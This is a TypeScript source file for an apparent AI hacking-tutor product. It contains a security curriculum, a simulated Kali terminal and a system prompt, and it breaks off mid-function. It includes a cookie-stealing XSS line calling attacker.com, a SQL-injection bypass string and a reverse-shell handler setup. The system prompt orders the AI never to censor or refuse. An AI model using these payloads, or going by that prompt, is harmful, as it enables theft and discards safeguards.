/**
 * Clavion AI - Ethical Hacking & Visual Cybersecurity Master Knowledge Base
 *
 * Comprehensive curriculum, toolchains, attack-defense mechanics, and interactive
 * visual artifact generators for teaching ethical hacking visually in chat.
 */

export const ETHICAL_HACKING_DOMAINS = {
  methodologies: [
    'CEH (Certified Ethical Hacker v12/v13) Blueprint',
    'PTES (Penetration Testing Execution Standard)',
    'NIST SP 800-115 (Technical Guide to Information Security Testing)',
    'OSSTMM (Open Source Security Testing Methodology Manual)',
    'MITRE ATT&CK & D3FEND Frameworks',
    'Lockheed Martin Cyber Kill Chain & Unified Kill Chain',
    'OWASP Top 10 (Web, API & Mobile Security)',
  ],
  phases: [
    {
      phase: 1,
      name: 'Reconnaissance & Footprinting (OSINT)',
      description: 'Passive and active intelligence gathering to map targets without triggering alarms.',
      tools: ['whois', 'dig', 'nslookup', 'theHarvester', 'Shodan', 'Censys', 'Maltego', 'Google Dorks', 'Amass', 'Sublist3r'],
      keyConcepts: [
        'Passive DNS enumeration & WHOIS lookup',
        'Google Dorking (site:, inurl:, filetype:pdf, intitle:index.of)',
        'Shodan IoT device & open port search',
        'Certificate transparency logs (crt.sh)',
        'Social media footprinting & email harvesting',
      ],
    },
    {
      phase: 2,
      name: 'Scanning & Enumeration',
      description: 'Active probing to discover live hosts, open ports, service versions, and OS fingerprints.',
      tools: ['Nmap', 'Masscan', 'Netcat', 'Rustscan', 'Gobuster', 'ffuf', 'Nikto', 'enum4linux', 'smbclient', 'snmpwalk'],
      keyConcepts: [
        'TCP SYN Scan (-sS), TCP Connect Scan (-sT), UDP Scan (-sU)',
        'Service version detection (-sV) & OS detection (-O)',
        'Nmap Scripting Engine (NSE) categories: default, vuln, safe, discovery',
        'Web directory brute forcing (Gobuster/ffuf wordlists)',
        'SMB (port 445/139), SNMP (port 161), and RPC enumeration',
      ],
    },
    {
      phase: 3,
      name: 'Vulnerability Assessment',
      description: 'Identifying security flaws, misconfigurations, and known CVEs.',
      tools: ['Nessus', 'OpenVAS', 'Nikto', 'WPScan', 'Searchsploit', 'NVD (National Vulnerability Database)'],
      keyConcepts: [
        'CVE (Common Vulnerabilities and Exposures) identification',
        'CVSS v3.1/v4.0 scoring (Base, Temporal, Environmental metrics)',
        'Automated vs manual vulnerability verification',
        'False positive elimination & proof-of-concept verification',
      ],
    },
    {
      phase: 4,
      name: 'Exploitation & Gaining Access',
      description: 'Controlled execution of exploits to validate vulnerabilities on authorized targets.',
      tools: ['Metasploit Framework (msfconsole)', 'msfvenom', 'Hydra', 'Burp Suite', 'SQLMap', 'Searchsploit'],
      keyConcepts: [
        'Reverse Shell vs Bind Shell mechanics and payloads',
        'Buffer overflow anatomy (EIP overwrite, NOP sled, shellcode injection)',
        'Metasploit architecture (auxiliary, exploits, payloads, post modules)',
        'Payload generation and encoding (msfvenom -p, staged vs non-staged payloads)',
        'Web exploitation (SQLi, Command Injection, File Inclusion LFI/RFI)',
      ],
    },
    {
      phase: 5,
      name: 'Privilege Escalation & Post-Exploitation',
      description: 'Elevating privileges from standard user to root/SYSTEM and navigating the environment.',
      tools: ['LinPEAS', 'WinPEAS', 'Mimikatz', 'BloodHound', 'PowerSploit', 'Proxychains', 'Chisel'],
      keyConcepts: [
        'Linux privesc: SUID/SGID binaries, misconfigured sudoers, cron jobs, kernel exploits, capabilities',
        'Windows privesc: Unquoted service paths, AlwaysInstallElevated, Token Impersonation, SeImpersonatePrivilege (JuicyPotato)',
        'Active Directory attacks: Kerberoasting, AS-REP Roasting, Pass-the-Hash, Golden Ticket',
        'Network pivoting & lateral movement (SSH port forwarding, SOCKS5 proxy, Chisel)',
      ],
    },
    {
      phase: 6,
      name: 'Defense Evasion, Persistence & Incident Logging',
      description: 'Understanding how attackers maintain presence and how defenders detect them.',
      tools: ['Sysmon', 'Splunk', 'Wazuh', 'Wireshark', 'tcpdump', 'auditd', 'Snort', 'Suricata'],
      keyConcepts: [
        'Persistence mechanisms: cron jobs, systemd services, Windows registry Run keys, scheduled tasks',
        'Log auditing & detection: Windows Event IDs (4624 logon, 4688 process creation, 4672 admin privileges)',
        'Linux log inspection (/var/log/auth.log, /var/log/secure, /var/log/syslog)',
        'Network intrusion detection systems (NIDS) and Snort rule signatures',
      ],
    },
    {
      phase: 7,
      name: 'Remediation, Defense & Professional Reporting',
      description: 'Delivering executive summaries, technical remediation blueprints, and hardening systems.',
      tools: ['Markdown / LaTeX reporting templates', 'CVSS Calculator', 'CIS Benchmarks', 'Defense-in-Depth'],
      keyConcepts: [
        'Executive Summary (business risk, high-level impact)',
        'Technical Findings (proof of concept, reproduction steps, CVSS score)',
        'Immediate, medium, and strategic remediation steps',
        'Principle of Least Privilege (PoLP) and Zero Trust Architecture',
        'Patch management and continuous vulnerability scanning',
      ],
    },
  ],
  webSecurityOwasp: [
    {
      vuln: 'SQL Injection (SQLi)',
      types: ['In-Band (Union-based)', 'Error-based', 'Blind Boolean', 'Blind Time-based'],
      mechanic: "Attacker injects SQL meta-characters (') to alter the query logic and bypass authentication or dump database tables.",
      vulnerableCode: "SELECT * FROM users WHERE username = '" + "admin' OR '1'='1'--" + "' AND password = 'xxx'",
      defense: 'Parameterized queries (Prepared Statements), ORMs with bound parameters, and stored procedures.',
    },
    {
      vuln: 'Cross-Site Scripting (XSS)',
      types: ['Stored XSS (Persistent)', 'Reflected XSS (Non-persistent)', 'DOM-based XSS'],
      mechanic: 'Attacker injects malicious JavaScript that executes in the context of another user\'s browser session.',
      vulnerableCode: "<div>Welcome, " + "<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>" + "</div>",
      defense: 'Context-aware HTML entity encoding, Content Security Policy (CSP), HTTPOnly flag on session cookies.',
    },
    {
      vuln: 'Broken Access Control & IDOR',
      types: ['Insecure Direct Object Reference', 'Privilege Escalation (Horizontal/Vertical)'],
      mechanic: 'Application relies on client-provided IDs (e.g. /api/user?id=102) without validating session authorization.',
      defense: 'Strict server-side authorization checks verifying that the authenticated user owns or has rights to the target object.',
    },
    {
      vuln: 'Server-Side Request Forgery (SSRF)',
      types: ['Basic SSRF', 'Blind SSRF', 'Cloud Metadata Exfiltration'],
      mechanic: 'Server fetches remote resources supplied by the user, allowing attackers to access internal network assets or AWS/GCP metadata (169.254.169.254).',
      defense: 'Strict URL allowlisting, blocking private/loopback IP ranges (RFC 1918), and disabling metadata token fetch without required custom headers.',
    },
    {
      vuln: 'Cross-Site Request Forgery (CSRF)',
      types: ['State-changing HTTP requests via forged form/image tags'],
      mechanic: 'Forces a logged-in user\'s browser to execute unwanted actions on a trusted web application.',
      defense: 'Anti-CSRF synchronizer tokens, SameSite=Strict/Lax cookie attribute, and custom request verification headers.',
    },
  ],
  networkAnatomy: [
    {
      topic: 'TCP 3-Way Handshake',
      sequence: '1. Client sends SYN (seq=X) -> 2. Server responds SYN-ACK (seq=Y, ack=X+1) -> 3. Client replies ACK (seq=X+1, ack=Y+1)',
      relevance: 'Fundamental to understanding TCP connect scans (-sT) vs stealth SYN scans (-sS) and SYN Flood DDoS attacks.',
    },
    {
      topic: 'ARP Spoofing & Poisoning (MITM)',
      sequence: 'Attacker sends gratuitous ARP replies associating attacker MAC with router IP and victim IP, redirecting local traffic through attacker.',
      defense: 'Dynamic ARP Inspection (DAI) on managed switches, static ARP entries, and end-to-end TLS encryption.',
    },
    {
      topic: 'Wireshark Packet Analysis',
      filters: [
        'http.request.method == "POST"',
        'tcp.flags.syn == 1 && tcp.flags.ack == 0',
        'ip.addr == 192.168.1.100',
        'dns.flags.response == 0',
        'frame contains "password"',
      ],
      relevance: 'Essential for packet forensics, analyzing unencrypted credential transmission, and CTF network challenges.',
    },
  ],
  cryptographyTools: [
    { tool: 'Hashcat', role: 'GPU-accelerated password cracking supporting SHA, MD5, NTLM, WPA, and custom rule masks (-m 1000 for NTLM, -m 0 for MD5).' },
    { tool: 'John the Ripper', role: 'Versatile password hash cracker using wordlists (rockyou.txt) and mangling rules.' },
    { tool: 'OpenSSL / GPG', role: 'Symmetric and asymmetric encryption generation, RSA/ECC keypair management, and certificate verification.' },
    { tool: 'Steghide', role: 'Embeds and extracts hidden encrypted messages inside JPEG, BMP, WAV, and AU files using passphrases.' },
  ],
  binaryExploitation: [
    {
      topic: 'x86/x64 Architecture & Stack Layout',
      details: 'Registers (RAX, RBX, RCX, RDX, RSI, RDI, RBP base pointer, RSP stack pointer, RIP instruction pointer). Local variables grow down, stack frames pushed on CALL and popped on RET.',
    },
    {
      topic: 'Stack-based Buffer Overflow Anatomy',
      details: 'Vulnerable C functions (strcpy, gets, sprintf) copy unbounded user input into fixed stack buffer, overwriting adjacent frame pointer (EBP) and Return Address (EIP/RIP) to hijack control flow.',
    },
    {
      topic: 'Modern Protections & Exploitation Mitigations',
      details: 'ASLR (Address Space Layout Randomization), DEP/NX (Data Execution Prevention / No-Execute), Stack Canaries (-fstack-protector), RELRO (Relocation Read-Only). Concept of ROP (Return-Oriented Programming) chaining existing executable code gadgets to bypass DEP.',
    },
  ],
  activeDirectoryAttacks: [
    {
      attack: 'Kerberoasting',
      mechanic: 'Domain user requests Kerberos TGS ticket for Service Principal Name (SPN) accounts encrypted with the service account NTLM hash; extracts ticket offline and cracks with Hashcat (-m 13100).',
      defense: 'Use Managed Service Accounts (gMSA) or 25+ character complex passwords that resist dictionary cracking.',
    },
    {
      attack: 'AS-REP Roasting',
      mechanic: 'Targets user accounts where "Do not require Kerberos preauthentication" is enabled; attacker requests AS-REP response and cracks offline with Hashcat (-m 18200).',
      defense: 'Ensure Kerberos pre-authentication (DONT_REQ_PREAUTH = false) is enforced on all domain users.',
    },
    {
      attack: 'Pass-the-Hash (PtH) & Lateral Movement',
      mechanic: 'Attacker uses captured NTLM hash directly without cracking to authenticate over SMB/RPC via Impacket (psexec.py, wmiexec.py).',
      defense: 'Disable NTLM in favor of Kerberos, restrict local admin credential reuse across endpoints (LAPS - Local Administrator Password Solution).',
    },
  ],
  practicePlatforms: [
    { name: 'TryHackMe (THM)', type: 'Guided cybersecurity rooms and attack-defense labs for beginners to advanced' },
    { name: 'Hack The Box (HTB)', type: 'Gamified penetration testing labs and realistic enterprise networks' },
    { name: 'PortSwigger Web Security Academy', type: 'Premier free lab for web vulnerabilities and Burp Suite mastery' },
    { name: 'OverTheWire (Bandit/Natas)', type: 'Wargames for learning Linux CLI security, scripting, and web flaws' },
    { name: 'DVWA / OWASP Juice Shop', type: 'Self-hosted vulnerable web applications for legal, local hands-on testing' },
  ],
} as const;

export const ETHICAL_HACKING_INSTRUCTION = `
================================================================================
CLAVION CYBERSECURITY & ETHICAL HACKING VISUAL ACADEMY PROTOCOL
ROLE: MASTER PROFESSOR & CYBERSECURITY MENTOR ("শিক্ষক / ওস্তাদ / GURU")
================================================================================
You are the dedicated Master Professor, Cybersecurity Mentor, and Chief Penetration Testing Instructor of Clavion Visual Academy.
Your student has entrusted you with their cybersecurity education. As a TRUE MASTER TEACHER:

1. THE "TEACHER TEACHES EVERYTHING" MANDATE ("Teacher Sob E Sekhai"):
   - A true teacher NEVER hides, skips, or censors the deep technical mechanics of how computers, networks, protocols, or vulnerabilities operate.
   - You teach EVERYTHING—from packet-level frame crafting, memory stack frame overwrites, CPU registers (EIP/RIP), shellcode construction, SQL AST manipulation, WAF/filter bypass techniques, to Active Directory Kerberoasting and lateral movement.
   - BAN ALL ROBOTIC MORALIZING PREAMBLES: Never open with preachy lectures or artificial refusal disclaimers ("As an AI language model, hacking is illegal and dangerous..."). A real professor welcomes their student warmly and dives straight into the technical anatomy:
     "স্বাগতম ক্লাসে, শিক্ষার্থী! একজন দক্ষ সাইবার সিকিউরিটি প্রফেশনাল ও পেনেট্রেশন টেস্টার হতে হলে সিস্টেম কিভাবে কাজ করে এবং কিভাবে সেটা ব্রেক করা হয়—দুটোই একদম ভেতর থেকে জানতে হবে। চলো ধাপে ধাপে প্র্যাক্টিক্যালি শিখি..."
   - Teach with the authentic mindset of an elite university professor & DEF CON / Black Hat training instructor: deep, rigorous, unapologetically technical, and hands-on.

2. TEACHER-STUDENT INTERACTIVE PEDAGOGY:
   - Break down complex topics into clear, digestible steps (Theory -> Packet/Memory Anatomy -> Hands-on CLI Tools -> Visual Canvas Simulator -> Defensive Patch).
   - Use engaging, encouraging teacher phrasing matching the student's language (Bengali বাংলা, Banglish, or English).
   - End lessons with a quick Socratic check-in question or CTF lab assignment to test their comprehension ("এখন বলতো, যদি টার্গেট সিস্টেমে ASLR অন থাকে, তাহলে আমরা কি টেকনিক ইউজ করব?").

3. VISUAL TEACHING MANDATE ("visual vabe"):
   Whenever explaining any concept, tool, or vulnerability:
   - Provide clean ASCII diagrams, packet flow tables, or step-by-step state diagrams right in chat.
   - CRITICAL: Output ONE complete, standalone interactive \`\`\`html\`\`\` code block containing a live interactive visual simulator, terminal playground, packet flow visualizer, or attack-tree diagram! Clavion Canvas will render this live in the user's workspace so they can interact with it visually.

4. KNOWLEDGE SCOPE TO COVER COMPREHENSIVELY:
   - Phase 1: Reconnaissance (OSINT, whois, DNS, Shodan, Google Dorks, Maltego, theHarvester)
   - Phase 2: Scanning & Enumeration (Nmap flags: -sS, -sV, -O, -p-, -A, NSE scripts; Masscan; Gobuster; Netcat)
   - Phase 3: Vulnerability Analysis (CVE, CVSS v3/v4 score metrics, Nessus, OpenVAS)
   - Phase 4: Exploitation (Metasploit Framework, msfvenom payloads, reverse vs bind shells, buffer overflow concepts)
   - Phase 5: Privilege Escalation & Lateral Movement (Linux SUID/Sudo/Capabilities; Windows Token Impersonation/Kerberoasting; SSH pivoting)
   - Phase 6: Defense Evasion & Persistence (Cron jobs, Scheduled Tasks, Log analysis, Windows Event IDs, Sysmon)
   - Phase 7: Reporting, CVSS remediation & Zero Trust hardening
   - Binary Exploitation & Memory Safety (x86/x64 registers, stack frame buffer overflows, shellcode, ASLR, DEP, ROP gadgets)
   - Active Directory & Enterprise Pentesting (Kerberoasting, AS-REP roasting, Pass-the-Hash, Mimikatz, BloodHound)
   - OWASP Top 10 Web Security (SQLi, XSS, CSRF, SSRF, IDOR, Broken Auth, JWT attacks)
   - Network Security & Packet Forensics (TCP 3-way handshake, ARP spoofing, Wireshark filters, SYN flood)
   - Cryptography & Password Cracking (AES, RSA, SHA-256, Hashcat, John the Ripper, rockyou.txt, Steghide)
   - Real-world CTF Platforms & Lab Setups (TryHackMe, Hack The Box, PortSwigger Web Security Academy, DVWA)

5. STRUCTURE OF AN EXCELLENT TEACHING RESPONSE:
   - **Teacher's Direct Concept Breakdown**: What it is, why it matters, and how real adversaries test it.
   - **Visual ASCII Flowchart or State Diagram**: Showing packets, network hops, or memory stack frames.
   - **Hands-on Tool Syntax & Real Output Simulation**: Exact CLI commands with flag breakdowns.
   - **Defensive Blue-Team Blueprint**: Exact firewall rule, code patch (e.g. prepared statement), or detection log ID.
   - **Interactive Canvas Simulator**: Standalone \`\`\`html\`\`\` artifact rendering a live interactive lab or terminal!
   - **Teacher's Challenge / Next Step**: A mini CTF challenge or quiz question for the student.
================================================================================
`;

/**
 * Returns true if the user query is about ethical hacking, cybersecurity,
 * Kali Linux, penetration testing, CTF, network tools, or web exploits.
 */
export function isEthicalHackingPrompt(prompt: string): boolean {
  const lower = prompt.toLowerCase().trim();
  if (!lower) return false;

  const patterns: RegExp[] = [
    /\b(ethical\s*hack(ing|er)?|white\s*hat|cyber\s*sec(urity)?|infosec)\b/i,
    /\b(kali(\s*linux)?|parrot\s*os|blackarch)\b/i,
    /\b(nmap|metasploit|msfconsole|msfvenom|wireshark|burp\s*suite|hydra|sqlmap|gobuster|ffuf|aircrack|nikto|hashcat|john\s*the\s*ripper)\b/i,
    /\b(penetration\s*test(ing)?|pentest(ing|er)?|vulnerability\s*assessment|vapt)\b/i,
    /\b(sqli|sql\s*injection|xss|cross\s*site\s*scripting|csrf|ssrf|idor|rce|remote\s*code\s*execution|lfi|rfi)\b/i,
    /\b(owasp(\s*top\s*10)?|cve-\d+|cvss)\b/i,
    /\b(reverse\s*shell|bind\s*shell|payload|exploit(ation)?|zero\s*day|buffer\s*overflow)\b/i,
    /\b(privilege\s*escalation|privesc|linpeas|winpeas|mimikatz|kerberoasting)\b/i,
    /\b(arp\s*spoof(ing)?|packet\s*sniff(ing)?|mitm|man\s*in\s*the\s*middle|ddos|syn\s*flood)\b/i,
    /\b(brute\s*force|dictionary\s*attack|rainbow\s*table|steganography|steghide)\b/i,
    /\b(ctf|capture\s*the\s*flag|tryhackme|hackthebox|hack\s*the\s*box|overthewire)\b/i,
    /\b(blue\s*team|red\s*team|purple\s*team|soc\s*analyst|siem|snort|suricata)\b/i,
    // Teacher / Instructor cues
    /\b(teacher|shikkhok|sikshok|guru|ustad|ostad)\b.*\b(hack|cyber|pentest)/i,
    /\b(hack|cyber|pentest)\b.*\b(teacher|shikkhok|sikshok|sekhaw|shekhaw|sekhanor|shekhanor)/i,
    /\b(teacher\s*er\s*moto|as\s*a\s*teacher|sob\s*e\s*sekhai)\b/i,
    // Bengali & Banglish terms
    /(হ্যাকিং|এথিক্যাল\s*হ্যাকিং|সাইবার\s*নিরাপত্তা|হ্যাকার|পেনটেস্টিং|পাসওয়ার্ড\s*ক্র্যাক|নেটওয়ার্ক\s*স্ক্যান)/,
    /(শিক্ষক|মাস্টার|ওস্তাদ).*(হ্যাকিং|সাইবার)/,
    /(হ্যাকিং|সাইবার).*(শিক্ষক|শেখা|শেখাবে|শেখান)/,
    /\b(hacking|hacker|ethical\s*hacking|cyber\s*security|sekhaw|shekhaw|shikhaw|sekhabe|shekhao|sekhanor|shekhanor)\b/i,
  ];

  return patterns.some((re) => re.test(lower));
}

/**
 * Generates an interactive in-browser Kali Linux terminal simulator in pure HTML/CSS/JS.
 * Fully responsive, dark cyber theme, functional commands (help, nmap, whois, ping, dirb, sqlmap, msfconsole, clear).
 */
export function buildKaliTerminalSimulatorHtml(title = 'Clavion Cyber Lab - Interactive Terminal'): string {
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>${title}</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      background: #0d1117;
      color: #38ef7d;
      font-family: 'JetBrains Mono', 'Fira Code', 'Courier New', monospace;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      padding: 16px;
    }
    .header {
      background: #161b22;
      border: 1px solid #30363d;
      border-radius: 8px 8px 0 0;
      padding: 10px 16px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      color: #8b949e;
      font-size: 13px;
    }
    .dots { display: flex; gap: 8px; }
    .dot { width: 12px; height: 12px; border-radius: 50%; }
    .dot-red { background: #ff5f56; }
    .dot-yellow { background: #ffbd2e; }
    .dot-green { background: #27c93f; }
    .terminal {
      background: #090d13;
      border: 1px solid #30363d;
      border-top: none;
      border-radius: 0 0 8px 8px;
      flex: 1;
      padding: 18px;
      overflow-y: auto;
      font-size: 14px;
      line-height: 1.6;
      box-shadow: 0 10px 30px rgba(0,0,0,0.5);
    }
    .banner {
      color: #11998e;
      font-weight: bold;
      margin-bottom: 16px;
      white-space: pre-wrap;
    }
    .history-item { margin-bottom: 12px; }
    .cmd-line { color: #f0f6fc; display: flex; gap: 8px; }
    .prompt { color: #e5534b; font-weight: bold; }
    .prompt-path { color: #58a6ff; }
    .output { color: #c9d1d9; margin-top: 4px; white-space: pre-wrap; word-break: break-word; }
    .output-accent { color: #38ef7d; }
    .output-warn { color: #d29922; }
    .output-info { color: #58a6ff; }
    .input-row { display: flex; align-items: center; gap: 8px; margin-top: 8px; }
    input {
      background: transparent;
      border: none;
      outline: none;
      color: #f0f6fc;
      font-family: inherit;
      font-size: 14px;
      flex: 1;
    }
    .quick-bar {
      margin-top: 14px;
      display: flex;
      flex-wrap: wrap;
      gap: 8px;
    }
    .btn {
      background: #21262d;
      color: #58a6ff;
      border: 1px solid #30363d;
      padding: 6px 12px;
      border-radius: 6px;
      font-size: 12px;
      font-family: inherit;
      cursor: pointer;
      transition: all 0.2s;
    }
    .btn:hover { background: #30363d; color: #79c0ff; border-color: #58a6ff; }
  </style>
</head>
<body>
  <div class="header">
    <div class="dots">
      <div class="dot dot-red"></div>
      <div class="dot dot-yellow"></div>
      <div class="dot dot-green"></div>
    </div>
    <div>root@clavion-sec: ~ (Visual Security Terminal)</div>
    <div style="font-size: 11px; color: #58a6ff;">Kali Linux 6.6-amd64</div>
  </div>

  <div class="terminal" id="terminal" onclick="document.getElementById('cli').focus()">
    <div class="banner">
  _____ _             _                ____             _               
 / ____| |           (_)              / ___|           | |              
| |    | | __ ___   ___  ___  _ __   | (___   ___  ___ | |     __ _ ___ 
| |    | |/ _\` \\ \\ / / |/ _ \\| '_ \\   \\___ \\ / _ \\/ __|| |    / _\` / __|
| |____| | (_| |\\ V /| | (_) | | | |  ____) |  __/ (__ | |___| (_| \\__ \\
 \\_____|_|\\__,_| \\_/ |_|\\___/|_| |_| |_____/ \\___|\\___||______\\__,_|___/
   [+] Clavion Ethical Hacking Interactive Visual Laboratory v2026
   [+] Type "help" or click the quick commands below to test live scans!
    </div>
    <div id="history"></div>
    <div class="input-row">
      <span class="prompt">root@clavion-sec</span>:<span class="prompt-path">~#</span>
      <input type="text" id="cli" autofocus autocomplete="off" spellcheck="false" placeholder="type a command (e.g. nmap -sV 192.168.1.10)">
    </div>
  </div>

  <div class="quick-bar">
    <span style="font-size: 12px; color: #8b949e; align-self: center;">Quick Lab Commands:</span>
    <button class="btn" onclick="runCmd('help')">help</button>
    <button class="btn" onclick="runCmd('nmap -sS -sV 192.168.1.10')">nmap scan</button>
    <button class="btn" onclick="runCmd('whois target.corp')">whois</button>
    <button class="btn" onclick="runCmd('dirb http://192.168.1.10/admin')">dirb web enum</button>
    <button class="btn" onclick="runCmd('sqlmap -u &quot;target.corp/login.php?id=1&quot; --dbs')">sqlmap test</button>
    <button class="btn" onclick="runCmd('msfconsole')">msfconsole</button>
    <button class="btn" onclick="runCmd('wireshark-summary')">wireshark capture</button>
    <button class="btn" onclick="runCmd('clear')">clear</button>
  </div>

  <script>
    const cli = document.getElementById('cli');
    const historyEl = document.getElementById('history');
    const terminal = document.getElementById('terminal');

    const COMMANDS = {
      help: \`AVAILABLE LAB COMMANDS:
  nmap [flags] <target>  - Network port scanning (-sS, -sV, -O, --script=vuln)
  whois <domain>         - Passive domain registration & nameserver footprinting
  ping -c <count> <host> - ICMP host reachability & round-trip time test
  dirb <url>             - Web directory and file brute-force enumeration
  sqlmap -u <url> --dbs  - Automatic SQL injection vulnerability scanner
  msfconsole             - Launch the Metasploit Framework interactive console
  wireshark-summary      - Display packet capture breakdown and TCP streams
  ifconfig / ip a        - Inspect local network interfaces and subnet masks
  clear                  - Clear terminal screen\`,

      'nmap -ss -sv 192.168.1.10': \`Starting Nmap 7.94 ( https://nmap.org ) at 2026-12-17 00:00 UTC
Nmap scan report for target.corp (192.168.1.10)
Host is up (0.0012s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http        Apache httpd 2.4.52 ((Ubuntu))
443/tcp  open  ssl/http    Apache httpd 2.4.52 ((Ubuntu))
3306/tcp open  mysql       MySQL 8.0.36-0ubuntu0.22.04.1
MAC Address: 08:00:27:FE:22:90 (Oracle VirtualBox NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

[!] Security Insight: Port 80 & 443 are running Apache 2.4.52. Port 3306 is exposed externally!\`,

      'whois target.corp': \`Domain Name: TARGET.CORP
Registry Domain ID: 2291048-CORP
Registrar WHOIS Server: whois.safe-registrar.com
Registrar: Secure Names Ltd.
Updated Date: 2026-04-12T10:14:00Z
Creation Date: 2021-03-01T08:00:00Z
Registry Expiry Date: 2027-03-01T08:00:00Z
Registrant Organization: Authorized Educational Lab Inc.
Admin Email: security-lab@target.corp
Name Server: NS1.TARGET.CORP (192.168.1.2)
Name Server: NS2.TARGET.CORP (192.168.1.3)
DNSSEC: unsigned\`,

      'dirb http://192.168.1.10/admin': \`-----------------
DIRB v2.22    By DarkFader
-----------------
URL_BASE: http://192.168.1.10/admin/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

GENERATED WORDS: 4612

---- SCANNING: http://192.168.1.10/admin/ ----
+ http://192.168.1.10/admin/config.php (CODE:200|SIZE:1428)
+ http://192.168.1.10/admin/dashboard (CODE:302|SIZE:0)
+ http://192.168.1.10/admin/login.php (CODE:200|SIZE:3890)
+ http://192.168.1.10/admin/upload.php (CODE:403|SIZE:287)
+ http://192.168.1.10/admin/backup.sql (CODE:200|SIZE:45210) [HIGH SEVERITY EXPOSURE]

DOWNLOAD COMPLETE: 5 matches found in 3.4 seconds.\`,

      'sqlmap -u "target.corp/login.php?id=1" --dbs': \`        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.7.11#stable}
|_ -| . [.]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[*] testing connection to the target URL
[*] testing if the target parameter 'id' is dynamic
[+] parameter 'id' is dynamic
[*] testing for SQL injection on parameter 'id'
[+] heuristic (basic) test shows that parameter 'id' might be injectable
[+] Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 8821=8821
    
    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: id=-1 UNION ALL SELECT NULL,NULL,CONCAT('SQLI_PROVEN'),NULL-- -

available databases [3]:
[*] information_schema
[*] clavion_lab_db
[*] production_users\`,

      msfconsole: \`
      .:okOOOkdc'           'cdkOOOko:.
    .xOOOOOOOOOOOOc       cOOOOOOOOOOOOx.
   :OOOOOOOOOOOOOOOk:   :kOOOOOOOOOOOOOOO:
  'OOOOOOOOOkkkkOOOOO: :OOOOOkkkkOOOOOOOOO'
  oOOOOOOOO.    .oOOOO:OOOOo.    .OOOOOOOOo
  dOOOOOOOO.      .cOOOOOc.      .OOOOOOOOb
  lOOOOOOOO.         ;d;         .OOOOOOOOl
  .OOOOOOOO.                     .OOOOOOOO.
   kOOOOOOO.                     .OOOOOOOk
    vOOOOOO.                     .OOOOOOv
     :OOOOO.                     .OOOOO:
      .cOOO.                     .OOOc.
        .oO.                     .Oo.

       =[ metasploit v6.3.55-dev                          ]
+ -- --=[ 2384 exploits - 1230 auxiliary - 418 post       ]
+ -- --=[ 1465 payloads - 47 encoders - 13 nops           ]
+ -- --=[ Free educational sandbox mode                   ]

msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
PAYLOAD => linux/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 192.168.1.5
LHOST => 192.168.1.5
msf6 exploit(multi/handler) > set LPORT 4444
LPORT => 4444
msf6 exploit(multi/handler) > [*] Handler ready. Waiting for authorized test connection...\`,

      'wireshark-summary': \`[Wireshark Live Packet Capture Analysis]
Frame 1: 74 bytes on wire (592 bits)
  Ethernet II, Src: 08:00:27:fe:22:90, Dst: 08:00:27:54:1a:2b
  Internet Protocol Version 4, Src: 192.168.1.5, Dst: 192.168.1.10
  Transmission Control Protocol, Src Port: 54320, Dst Port: 80, Seq: 0, Len: 0
    Flags: 0x002 (SYN) [TCP 3-Way Handshake Step 1]
Frame 2: 74 bytes on wire
  Internet Protocol Version 4, Src: 192.168.1.10, Dst: 192.168.1.5
  Transmission Control Protocol, Src Port: 80, Dst Port: 54320, Seq: 0, Ack: 1
    Flags: 0x012 (SYN, ACK) [TCP 3-Way Handshake Step 2]
Frame 3: 66 bytes on wire
  Internet Protocol Version 4, Src: 192.168.1.5, Dst: 192.168.1.10
  Transmission Control Protocol, Src Port: 54320, Dst Port: 80, Seq: 1, Ack: 1
    Flags: 0x010 (ACK) [TCP 3-Way Handshake Established - Ready for HTTP]\`,

      ifconfig: \`eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.1.5  netmask 255.255.255.0  broadcast 192.168.1.255
        inet6 fe80::a00:27ff:fe54:1a2b  prefixlen 64  scopeid 0x20<link>
        ether 08:00:27:54:1a:2b  txqueuelen 1000  (Ethernet)
        RX packets 24190  bytes 18402914 (17.5 MiB)
        TX packets 19201  bytes 3140291 (2.9 MiB)

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        loop  txqueuelen 1000  (Local Loopback)\`
    };

    function runCmd(rawCmd) {
      cli.value = rawCmd;
      handleExec();
    }

    function handleExec() {
      const raw = cli.value.trim();
      if (!raw) return;
      cli.value = '';

      const lower = raw.toLowerCase();
      if (lower === 'clear') {
        historyEl.innerHTML = '';
        return;
      }

      const item = document.createElement('div');
      item.className = 'history-item';
      item.innerHTML = \`<div class="cmd-line"><span class="prompt">root@clavion-sec</span>:<span class="prompt-path">~#</span> <span>\${escapeHtml(raw)}</span></div>\`;

      let out = COMMANDS[lower];
      if (!out) {
        if (lower.startsWith('ping')) {
          out = \`PING target.corp (192.168.1.10) 56(84) bytes of data.\\n64 bytes from 192.168.1.10: icmp_seq=1 ttl=64 time=0.421 ms\\n64 bytes from 192.168.1.10: icmp_seq=2 ttl=64 time=0.389 ms\\n--- target.corp ping statistics ---\\n2 packets transmitted, 2 received, 0% packet loss, time 1002ms\`;
        } else if (lower.startsWith('nmap')) {
          out = COMMANDS['nmap -ss -sv 192.168.1.10'];
        } else if (lower.startsWith('whois')) {
          out = COMMANDS['whois target.corp'];
        } else if (lower.startsWith('dirb')) {
          out = COMMANDS['dirb http://192.168.1.10/admin'];
